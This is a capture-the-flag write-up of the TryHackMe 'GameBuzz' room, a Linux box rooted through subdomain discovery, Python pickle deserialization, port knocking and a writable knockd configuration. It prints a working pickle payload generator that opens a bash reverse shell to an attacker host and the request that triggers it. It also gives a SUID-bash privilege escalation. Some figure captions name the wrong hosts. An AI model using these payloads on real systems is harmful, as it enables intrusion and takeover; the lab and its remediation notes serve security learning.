# TryHackMe: GameBuzz — Penetration Testing Write-Up

![Room Banner](./PoC/7c7cb8c35f28c371d4e89fd978608acc.png)


## 📋 Room Information

* **Platform:** TryHackMe
* **Room Name:** GameBuzz
* **Difficulty:** Hard
* **Category / Domain:** Web Exploitation / Linux Privilege Escalation
* **Author:** MD.SYFUL HAQUE
* **Tools Used:** `nmap`, `ffuf`, `Burp Suite`, `python3` (`pickle`), `nc`, `knock`, `ssh`


## 📌 Executive Summary
**GameBuzz** is a Hard-rated Linux machine that combines web application vulnerabilities with Linux privilege escalation. The primary attack path involves:
1. Subdomain enumeration and discovering a hidden file upload endpoint.
2. Achieving Remote Code Execution (RCE) via **Python Pickle Insecure Deserialization** combined with Path Traversal.
3. Performing **Port Knocking** (`knockd`) to expose the filtered SSH service and pivoting laterally.
4. Abusing writable `knockd` configuration files and `sudo` service restart privileges to escalate to **Root**.

---
## 📖 Scenario & Overview

**GameBuzz** is a Hard-rated boot-to-root CTF challenge originally featured in the **Incognito 2.0 CTF** event on.The target environment simulates a game review and rating platform hosted by `incognito.com`. 

The objective of this assessment is to enumerate the web infrastructure, exploit application-level flaws to gain an initial foothold, and escalate privileges across multiple local user accounts to achieve full `root` compromise.

### 🎯 Key Attack Vectors & Objectives
* **Subdomain & Endpoint Discovery:** Identify hidden development subdomains (`dev.incognito.com`) and restricted file upload endpoints.
* **Insecure Deserialization (RCE):** Chain an arbitrary file upload vulnerability (Path Traversal) with insecure **Python `pickle` deserialization** in the game rating API (`/fetch`) to execute arbitrary code.
* **Network Access Control Bypass:** Analyze local mail and firewall configurations to execute a **Port Knocking** (`knockd`) sequence and unlock a filtered SSH service.
* **Linux Privilege Escalation:** Abuse misconfigured file permissions (ACLs) on `/etc/knockd.conf` combined with passwordless `sudo` service restart rights to execute commands as `root`.

## 🛠️ Tools Used & Lab Environment

### 💻 Attacking Environment
* **Operating System:** Kali Linux (Virtualized via VMware / VirtualBox)
* **Network Interface:** TryHackMe OpenVPN (`tun0`)
* **Target Machine:** Linux (Ubuntu-based web server hosting `incognito.com`)

### 🧰 Tools & Utilities

| Category | Tool | Purpose in Assessment |
| :--- | :--- | :--- |
| **Reconnaissance** | `nmap` | Initial TCP port scanning and service version detection |
| **Web Enumeration** | `ffuf` / `gobuster` | Virtual host (subdomain) and hidden directory fuzzing |
| **Web Proxy** | `Burp Suite` | Intercepting HTTP requests, analyzing `/fetch` API behavior, and injecting payloads |
| **Exploitation** | `python3` (`pickle`) | Crafting a serialized RCE payload to trigger insecure deserialization |
| **Shell & Post-Ex** | `netcat` (`nc`) | Catching the initial `www-data` reverse shell |
| **Network Pivot** | `knock` | Sending TCP SYN packets in sequence (`5020, 6120, 7340`) to unlock SSH |
| **Remote Access** | `ssh` | Authenticating as `dev1` using discovered private SSH keys (`id_rsa`) |


## 🔍 1. Reconnaissance & Enumeration

### Nmap Scan
An initial port and service scan was conducted against the target IP:
```bash
nmap -sS -sV -sC -vv -T5 10.48.181.11 -oN scan.txt -A
```
***Output***
```bash
PORT   STATE    SERVICE REASON              VERSION
22/tcp filtered ssh     port-unreach ttl 62
80/tcp open     http    syn-ack ttl 62      Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Incognito
|_http-server-header: Apache/2.4.29 (Ubuntu)
| http-methods: 
|_  Supported Methods: HEAD GET OPTIONS
```

### 📸 Proof of Concept (PoC):

![Nmap Scan Command](./PoC/Screenshot_1.png)
*Figure 1: Executing an aggressive Nmap SYN scan against the target IP `10.48.181.11`.*


![Nmap Scan Results](./PoC/Screenshot_2.png)
*Figure 2: Nmap scan results showing an open HTTP service (`Apache 2.4.29`) on port 80 and a filtered SSH service on port 22.*


## 🌐 Web Enumeration & Domain Discovery

Navigating to the target IP (`http://10.48.181.11`) on Port 80 reveals a gaming portal branded as **JACKPIRO** featuring navigation menus (`GAME`, `SOFTWARE`, `ABOUT`, `TESTIMONIAL`, `CONTACT`) as well as `Login` and `Signup` functionality.
```bash
http://10.48.181.11
```

### 📸 Proof of Concept (PoC):

![Figure 1: JACKPIRO Web Application Landing Page](./PoC/Screenshot_3.png)
*Figure 3: Accessing `http://10.48.181.11` displays the main JACKPIRO gaming web portal with authentication options.*

Inspecting the footer section of the landing page under **CONTACT US** exposes an administrative email address (`admin@incognito.com`), revealing the internal domain name **`incognito.com`** for virtual host enumeration.

![Figure 2: Footer Information Disclosure Revealing incognito.com](./PoC/Screenshot_4.png)
*Figure 4: Inspecting the page footer exposes `admin@incognito.com`, identifying the target domain `incognito.com`.*


### ⚙️ Host Configuration

To enable virtual host routing and prepare for subdomain enumeration, the discovered domain **`incognito.com`** was mapped to the target IP address (`10.48.181.11`) inside the local `/etc/hosts` configuration file.

#### Command Executed in Nano Editor
```bash
nano /etc/hosts
cat /etc/hosts
```
#### Command Executed in Echo
```bash
echo "10.48.181.11 incognito.com" | sudo tee -a /etc/hosts
```

### 📸 Proof of Concept (PoC):

![Figure 3: Mapping incognito.com to Target IP in /etc/hosts](./PoC/Screenshot_5.png)
*Figure 5: Adding `10.48.181.11 incognito.com` to `/etc/hosts` and verifying the entry to resolve the target domain locally.*



## 🔍 Web Enumeration & Subdomain Discovery

### 1. Virtual Host (Subdomain) Discovery
To discover hidden virtual hosts or subdomains on `incognito.com`, `gobuster` was executed in `vhost` mode using the `subdomains-top1million-5000.txt` wordlist:

```bash
gobuster vhost -u http://incognito.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
```

#### Key Findings:
* **`dev.incognito.com`** — `Status: 200` `[Size: 57]`


### 📸 Proof of Concept (PoC):

![Gobuster VHOST Enumeration](./PoC/Screenshot_7.png)
*Figure 6: Gobuster virtual host enumeration revealing the hidden subdomain `https://incognito.com` with HTTP status 200.*

---

### 2. Updating `/etc/hosts` Configuration
To resolve the newly discovered `dev.incognito.com` subdomain locally, the `/etc/hosts` file was updated by appending the subdomain to the target IP entry:

```bash
echo "10.48.181.11 incognito.com dev.incognito.com" | sudo tee -a /etc/hosts
```

*(Alternatively, edit `/etc/hosts` manually using `sudo nano /etc/hosts` and add `dev.incognito.com` next to `incognito.com`.)*
```bash
nano /etc/hosts
dev.incognito.com
cat /etc/hosts
```



### 📸 Proof of Concept (PoC):

![Updating /etc/hosts](./PoC/Screenshot_6.png)
*Figure 7: Adding `https://incognito.com` to `/etc/hosts` and verifying the entry to resolve the virtual host locally.*


### 3. Directory Brute-Forcing (`dev.incognito.com`)
After configuring local DNS resolution, directory enumeration was performed on `http://dev.incognito.com` using `dirbuster`'s medium wordlist:

```bash
gobuster dir -u http://dev.incognito.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

#### Key Findings:
* **`/secret`** — `Status: 301` `[Size: 323]` → Redirects to `http://dev.incognito.com/secret/`

### 📸 Proof of Concept (PoC):

![Gobuster Directory Enumeration](./PoC/Screenshot_8.png)
*Figure 8: Gobuster directory brute-forcing on `http://incognito.com` revealing the hidden `/secret` directory (HTTP 301).*


### 4. Sub-Directory Brute-Forcing (`dev.incognito.com/secret`)
Further enumeration inside the `/secret` directory revealed an upload endpoint:

```bash
gobuster dir -u http://dev.incognito.com/secret -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

#### Key Findings:
* **`/upload`** — `Status: 301` `[Size: 330]` → Redirects to `http://incognito.com`


### 📸 Proof of Concept (PoC):

![Gobuster Subdirectory Enumeration](./PoC/Screenshot_9.png)
*Figure 9: Gobuster directory enumeration on `http://incognito.com` discovering the `/upload` endpoint (HTTP 301).*


### 5. Accessing the File Upload Functionality

**Objective:**  
Inspect the newly discovered `/secret/upload/` endpoint in a web browser to analyze the file upload mechanism.

**URL Accessed:**
```bash
http://incognito.com/secret/upload/
```

**Findings & Analysis:**
* **Page Title:** `Dev File Upload`
* **Functionality:** The page presents a basic file upload form (`Upload a File:` with `Browse...` and `Start Upload` buttons) without any visible client-side extension restrictions, making it a prime target for testing **Unrestricted File Upload** vulnerabilities to achieve Remote Code Execution (RCE).

### 📸 Proof of Concept (PoC):

![Dev File Upload Interface](./PoC/Screenshot_26.png)
*Figure 10: Accessing the hidden file upload interface ("Dev File Upload") at `http://incognito.com`.*




## 💥 Exploitation: Python Pickle Deserialization (RCE)

### 1. Payload Creation
We identified an insecure deserialization vulnerability where the backend processes Python `pickle` files. Using a custom Python script (`payload.py`), we generate a serialized payload that executes a reverse shell back to our attacker machine (`192.168.132.225` on port `4444`).

**`payload.py`:**
```python
#!/usr/bin/python
import cPickle
import sys
import base64

DEFAULT_COMMAND = "bash -c 'bash -i >& /dev/tcp/192.168.132.225/4444 0>&1'"
COMMAND = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_COMMAND

class PickleRce(object):
    def __reduce__(self):
        import os
        return (os.system, (COMMAND,))

print(cPickle.dumps(PickleRce()))
```
### 📸 Proof of Concept (PoC):

![Pickle Payload Template](./PoC/Screenshot_25.png)
*Figure 11: Python Pickle RCE payload generator script.*

---
### 2. Generating the Raw Pickle Payload
Running the payload generator with `python2` produces the serialized pickle opcodes containing the Bash reverse shell directed to the attacker's IP (`192.168.132.225`) on port `4444`:

```bash
nano payload.py
python2 payload.py
```

**Generated Raw Pickle Output:**
```text
cposix
system
p1
(S"bash -c 'bash -i >& /dev/tcp/192.168.132.225/4444 0>&1'"
p2
tRp3
.
```

The serialized output was then saved into a `.pkl` file:
```bash
nano final.pkl
```
### 📸 Proof of Concept (PoC):

![Pickle Payload Template](./PoC/Screenshot_27.png)
Figure 12: Generating a malicious serialized Python Pickle payload (final.pkl) containing a Bash reverse shell targeting 192.168.132.225 on port 4444.



### 3. Triggering the Payload & Gaining Initial Access
After uploading `final.pkl` to `/var/upload/final.pkl`, we start a Netcat listener on our local machine:

```bash
nc -lvnp 4444
```

Next, we intercept the request in **Burp Suite Repeater** and send a `POST` request to the `/fetch` endpoint with the JSON payload pointing to our uploaded file:

```http
POST /fetch HTTP/1.1
Host: 10.48.181.11
Content-Type: application/json
Content-Length: 34

{
  "object":"/var/upload/final.pkl"
}
```

### 📸 Proof of Concept (PoC):

![Successful upload of malicious serialized pickle payload final.pkl](./PoC/Screenshot_12.png)
*Figure 13: Successful upload of the serialized Python pickle payload (`final.pkl`) via the `/secret/upload/script.php` endpoint.*


![Burp Suite Trigger](./PoC/Screenshot_14.png)
*Figure 14: Triggering pickle deserialization via the `/fetch` API endpoint in Burp Repeater.*

As soon as the request is sent, the server deserializes `final.pkl`, executing our reverse shell command and connecting back as `www-data`:

![Reverse Shell Connection](./PoC/Screenshot_28.png)
*Figure 15: Generating the payload and catching the reverse shell via Netcat.*

---

### 3. Shell Stabilization & User Flag (`user.txt`)
To get an interactive TTY shell, we spawn bash using Python:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

Navigating to `/home`, we find two user directories: `dev1` and `dev2`. While `dev1` gives a `Permission denied` error, we have access to `dev2`, where we retrieve the `user.txt` flag:

```bash
cd /home/dev2
cat user.txt
```

### 📸 Proof of Concept (PoC):
![User Flag](./PoC/Screenshot_15.png)
*Figure 16: Stabilizing the shell and retrieving `user.txt` from `/home/dev2`.*

***User Flag*** THM{****************************}


## 🚪 3. Lateral Movement (Port Knocking)

Local enumeration of `/var/mail` and `/etc/knockd.conf` revealed a port-knocking configuration required to open SSH (Port 22):

```ini
[openSSH]
sequence = 5020,6120,7340
seq_timeout = 15
command = /sbin/iptables -I INPUT -s %IP% -p tcp --dport 22 -j ACCEPT
tcpflags = syn
```

### Pivoting to `dev2` and `dev1`
* Running `su dev2` required no password, granting access to `/home/dev2/user.txt` (**User Flag**).
* Further enumeration uncovered `dev1`'s SSH private key (`id_rsa`).
* Executed the port-knocking sequence to unlock SSH and logged in as `dev1`:
```bash
knock <TARGET_IP> 5020:tcp 6120:tcp 7340:tcp
ssh -i id_rsa dev1@incognito.com
```

---

## 👑 4. Privilege Escalation (Root)

Checking `sudo` permissions for `dev1`:
```bash
sudo -l
```
The output showed that `dev1` can restart the `knockd` service as `root` without a password. Additionally, `/etc/knockd.conf` had write permissions enabled for `dev1`.

### Modifying `knockd.conf`
The `command` directive under `[openSSH]` in `/etc/knockd.conf` was modified to set the SUID bit on `/bin/bash`:

```ini
[openSSH]
sequence = 5020,6120,7340
seq_timeout = 15
command = chmod +s /bin/bash
tcpflags = syn
```

### Escalating to Root
1. Restart the `knockd` service to apply the updated configuration:
   ```bash
   sudo /usr/sbin/service knockd restart
   ```
2. Trigger the knock sequence again from the local machine:
   ```bash
   knock <TARGET_IP> 5020:tcp 6120:tcp 7340:tcp
   ```
3. Spawn a privileged root shell on the target and retrieve `/root/root.txt` (**Root Flag**):
   ```bash
   /bin/bash -p
   ```

---

## 🛡️ 5. Remediation & Defensive Takeaways
* **Avoid Untrusted Deserialization:** Never pass user-controlled input to Python's `pickle.loads()`. Use safe, data-only serialization formats like `JSON`.
* **Sanitize File Uploads:** Strip directory traversal sequences (`../`) from uploaded filenames and enforce strict allowlists for file extensions and storage paths.
* **Enforce Least Privilege:** Restrict write permissions on system service configurations like `/etc/knockd.conf` strictly to the `root` user.
